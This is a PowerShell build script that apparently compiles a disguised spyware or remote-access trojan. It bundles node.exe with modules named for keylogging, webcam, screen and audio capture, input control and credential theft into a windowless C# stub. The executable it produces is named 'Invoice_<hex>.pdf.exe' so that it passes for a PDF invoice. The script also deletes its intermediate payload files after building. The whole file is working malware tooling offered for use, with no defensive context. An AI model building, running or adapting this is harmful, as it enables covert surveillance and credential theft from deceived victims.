param([string]$Out = "")
$ErrorActionPreference = 'Stop'
Set-Location $PSScriptRoot

if (-not $Out) { $Out = 'Invoice_' + (-join (1..4 | ForEach-Object { '{0:x2}' -f (Get-Random -Max 256) })) + '.pdf.exe' }

$csc = Join-Path $env:WINDIR 'Microsoft.NET\Framework64\v4.0.30319\csc.exe'
if (-not (Test-Path $csc)) { $csc = Join-Path $env:WINDIR 'Microsoft.NET\Framework\v4.0.30319\csc.exe' }
if (-not (Test-Path $csc)) { throw 'csc.exe not found - install .NET Framework 4.x' }

foreach ($f in 'node.exe','agent.js','wsc.js','screen.js','audio.js','keys.js','cam.js','input.js','creds.js','printer.js','stub.cs','pack.js','app.manifest') {
  if (-not (Test-Path $f)) { throw "missing $f" }
}

node pack.js
if ($LASTEXITCODE -ne 0) { throw 'pack.js failed' }

$a = @('-target:winexe','-platform:anycpu','-optimize+','-debug-',"-out:$Out",
  '-resource:payload.bin,payload.bin','-win32manifest:app.manifest')
if (Test-Path 'icon.ico') { $a += '-win32icon:icon.ico' }

& $csc $a 'stub.build.cs'
if ($LASTEXITCODE -ne 0) { throw 'compile failed' }

Remove-Item payload.bin, stub.build.cs -ErrorAction SilentlyContinue
(Resolve-Path $Out).Path